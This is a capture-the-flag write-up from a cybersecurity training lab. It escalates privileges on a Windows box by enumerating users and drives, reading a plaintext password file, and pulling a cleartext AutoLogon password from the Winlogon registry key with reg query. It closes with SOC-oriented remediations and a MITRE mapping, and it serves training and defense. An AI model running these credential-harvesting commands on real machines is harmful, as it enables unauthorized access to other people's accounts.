# 🖥️ Windows Box — Privilege Escalation

**Platform:** Jedha Cybersecurity  
**Category:** Privilege Escalation · Credential Harvesting  
**Difficulty:** Beginner / Intermediate  
**Status:** ✅ Complete — Flag obtained

---

## 📋 Table of Contents

1. [Objective](#-objective)
2. [Environment](#-environment)
3. [Step 1 — Initial Access via SSH](#-step-1--initial-access-via-ssh)
4. [Step 2 — System & User Enumeration](#-step-2--system--user-enumeration)
5. [Step 3 — Disk & Filesystem Enumeration](#-step-3--disk--filesystem-enumeration)
6. [Step 4 — Sensitive File Discovery](#-step-4--sensitive-file-discovery)
7. [Step 5 — Lateral Movement to Gina](#-step-5--lateral-movement-to-gina)
8. [Step 6 — Registry Credential Harvesting](#-step-6--registry-credential-harvesting)
9. [Step 7 — Access to Jake & Flag Retrieval](#-step-7--access-to-jake--flag-retrieval)
10. [Vulnerability Summary](#-vulnerability-summary)
11. [MITRE ATT&CK Mapping](#-mitre-attck-mapping)
12. [Key Takeaways (SOC Perspective)](#-key-takeaways-soc-perspective)

---

## 🎯 Objective

Starting from a **low-privilege account** (`Lp1`), escalate to an **Administrator-level user** and retrieve the flag.

> The lab simulates a realistic scenario where an attacker has gained initial access to a Windows machine with limited privileges and must escalate without using any exploit.

---

## 🌐 Environment

| Field | Value |
|-------|-------|
| Target IP | `10.10.3.4` |
| Initial user | `Lp1` |
| OS | Windows (Docker container) |
| Hostname | `DESKTOP-DK6OEO9` |
| Connection method | SSH |

---

## 🔵 Step 1 — Initial Access via SSH

The lab environment is started with the Jedha CLI, then we connect via SSH using the provided credentials.

```bash
jedha-cli start windows-box
ssh Lp1@10.10.3.4
# Password: naruto1
```

> ⚠️ **SSH Warning — Host Key Changed**  
> The SSH client raised a `REMOTE HOST IDENTIFICATION HAS CHANGED` warning.  
> This is because the Docker container was recreated and got a new host key.  
> **In a real SOC environment**, this would be a high-priority alert — it can indicate a Man-in-the-Middle (MitM) attack or host impersonation. The offending key must be removed from `known_hosts` before reconnecting.

```bash
ssh-keygen -f '/home/kali/.ssh/known_hosts' -R '10.10.3.4'
ssh Lp1@10.10.3.4
```

---

## 🔵 Step 2 — System & User Enumeration

Once connected, the first step is to understand the machine structure: who are the users, what groups exist, and what privileges does our current account have.

**List local groups:**
```powershell
net localgroup
```

```
Aliases for \\DESKTOP-DK6OEO9
*Administrators
*Backup Operators
*Remote Desktop Users
*Users
...
```

> This reveals the hostname and confirms that an **Administrators** group exists — our escalation target.

---

**Check current user identity and privileges:**
```powershell
whoami
whoami /priv
whoami /groups
```

```
desktop-dk6oeO9/Lp1

Privilege Name                  State
=============================== ========
SeDebugPrivilege                Enabled
SeImpersonatePrivilege          Enabled
SeChangeNotifyPrivilege         Enabled
SeCreateGlobalPrivilege         Enabled
```

> ⚠️ **SOC Note — Dangerous Privileges**  
> `SeImpersonatePrivilege` is enabled on a non-admin account. This is a well-known vector for token impersonation attacks (e.g., JuicyPotato, PrintSpoofer).  
> **MITRE ATT&CK: T1134 — Access Token Manipulation**

---

## 🔵 Step 3 — Disk & Filesystem Enumeration

Standard Windows enumeration only covers `C:`. We must check for additional drives.

```powershell
wmic logicaldisk
```

```
DeviceID  FileSystem  Size            FreeSpace
C:        NTFS        260,854,247,424  151,819,583,488
E:        NTFS        500,106,784,768   58,865,152,000
```

> A second drive **E:** is present. This is not visible by default and is a common place where users store files without thinking about access controls.

```powershell
cd E:
ls
```

```
drwxr-xr-x  Gina  Users  08/28/2024  Docs
drwxr-xr-x  Gina  Users  08/28/2024  Programs
```

> The drive belongs to another user: **Gina**. We can access it as `Lp1` — this is already an access control failure.

---

## 🔵 Step 4 — Sensitive File Discovery

Inside `E:/Docs`, two files are found.

```powershell
cd Docs
ls
```

```
-rw-r--r--  Gina  Users  08/28/2024  86373  clientData.csv
-rw-r--r--  Gina  Users  08/28/2024    111  private.txt
```

**Reading the password file:**
```powershell
type private.txt
```

```
facebook:Toasty
Computer:GinaTheBest
Instagram:glinettyIsWayTooPretty
Snap:DontSnapBack@Me
Netflix:Adrian20019
```

> 🚨 **CRITICAL — Plaintext Password File**  
> Gina stored her Windows password (`GinaTheBest`) and credentials for multiple services in a plaintext file on a shared drive, accessible to any user.  
> **MITRE ATT&CK: T1552.001 — Credentials In Files**

---

**Reading the data file:**
```powershell
type clientData.csv
```

```
id,first_name,last_name,email,addr,ip_address
1,Boris,Lademann,blademann0@reuters.com,...
2,Spencer,Semrad,ssemrad1@latimes.com,...
...
1000,Reese,MacPhee,rmacpheerr@fda.gov,...
```

> 🚨 **DATA EXPOSURE — 1,000 records of PII**  
> The CSV contains full names, email addresses, IP addresses, and what appear to be **Bitcoin wallet addresses** — all accessible without any access restriction to `Lp1`.

---

## 🔵 Step 5 — Lateral Movement to Gina

Using the password `GinaTheBest` found in `private.txt`, we access Gina's account and verify her privileges.

```powershell
whoami /groups
```

```
BUILTIN\Administrators   Mandatory group, Enabled by default, Enabled group, Group owner
BUILTIN\Users            Mandatory group, Enabled by default, Enabled group
```

> Gina is a member of the **local Administrators group**. This is a significant privilege escalation from `Lp1`.  
> However, the flag is not in Gina's profile. We need to go further.

---

## 🔵 Step 6 — Registry Credential Harvesting

A key Windows privilege escalation technique: querying the **Winlogon AutoLogon** registry key.  
Windows AutoLogon stores credentials to automatically log in a user at boot — often in **cleartext**.

```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

```
DefaultUserName   STRING   Jake
DefaultPassword   STRING   Tropical.
```

> 🚨 **CRITICAL — AutoLogon Credentials in Registry (Cleartext)**  
> The username and password for user `Jake` are stored in plaintext in the registry. Any user with standard registry read access can retrieve them.  
> **MITRE ATT&CK: T1552.002 — Credentials in Registry**

---

## 🔵 Step 7 — Access to Jake & Flag Retrieval

Using credentials `Jake / Tropical.`, we access Jake's account.

```powershell
net user Jake
```

```
User name:     Jake
Full Name:     Jake P.
Comment:       I code a lot. Java, mainframe.
Account active: Yes
```

```powershell
cd C:/Users/Jake
dir
```

```
-rw-r--r--  Jake  Administrators  08/28/2024  flag.txt
```

```powershell
type flag.txt
```

```
FLAG{W1nd0ws_B0x}
```

> ✅ **Flag obtained.** Jake is a member of the Administrators group — full privilege escalation achieved.

---

## 🛡️ Vulnerability Summary

| ID | Asset | Severity | Description |
|----|-------|----------|-------------|
| VUL-01 | `E:/Docs/private.txt` | 🔴 Critical | Plaintext credentials stored in a file accessible to all users |
| VUL-02 | Winlogon registry key | 🔴 Critical | Administrator credentials stored in cleartext in the registry |
| VUL-03 | `E:/Docs/clientData.csv` | 🟠 High | 1,000 PII records accessible without access control |
| VUL-04 | User `Lp1` privileges | 🟡 Medium | `SeImpersonatePrivilege` enabled on a non-admin account |

**Remediations:**
- Delete `private.txt` and enforce password manager usage (Bitwarden, KeePass)
- Disable Windows AutoLogon; clear `DefaultPassword` from the registry
- Apply strict ACLs on `E:/Docs` — sensitive files must not be world-readable
- Review and restrict local privilege assignments (Principle of Least Privilege)
- Enable Windows audit policies: logon events, registry access, object access

---

## 🗺️ MITRE ATT&CK Mapping

| Tactic | Technique | Description |
|--------|-----------|-------------|
| Discovery | T1083 | File and Directory Discovery |
| Discovery | T1082 | System Information Discovery |
| Discovery | T1069.001 | Permission Groups Discovery — Local Groups |
| Credential Access | T1552.001 | Unsecured Credentials: Credentials In Files |
| Credential Access | T1552.002 | Unsecured Credentials: Credentials in Registry |
| Lateral Movement | T1550.002 | Use Alternate Authentication Material |
| Privilege Escalation | T1134 | Access Token Manipulation (potential — SeImpersonatePrivilege) |

---

## 💡 Key Takeaways (SOC Perspective)

This lab demonstrates that **privilege escalation does not always require a sophisticated exploit**. Two simple misconfigurations were enough to go from a restricted user to full Administrator:

1. **Credential hygiene is a first-line defense.** Storing passwords in plaintext files or in the registry is a critical failure regardless of technical sophistication.

2. **Secondary drives and shared spaces must have the same access controls as primary volumes.** `E:/Docs` was completely open to any authenticated user.

3. **The Winlogon AutoLogon key is a well-known attacker target.** Monitoring registry reads on this key (via Windows audit policies or a SIEM rule) would have detected this attack.

4. **Excessive privileges on standard accounts** (`SeImpersonatePrivilege`) expand the attack surface significantly and should be audited regularly.

---

*Lab completed as part of the Jedha Cybersecurity training program.*
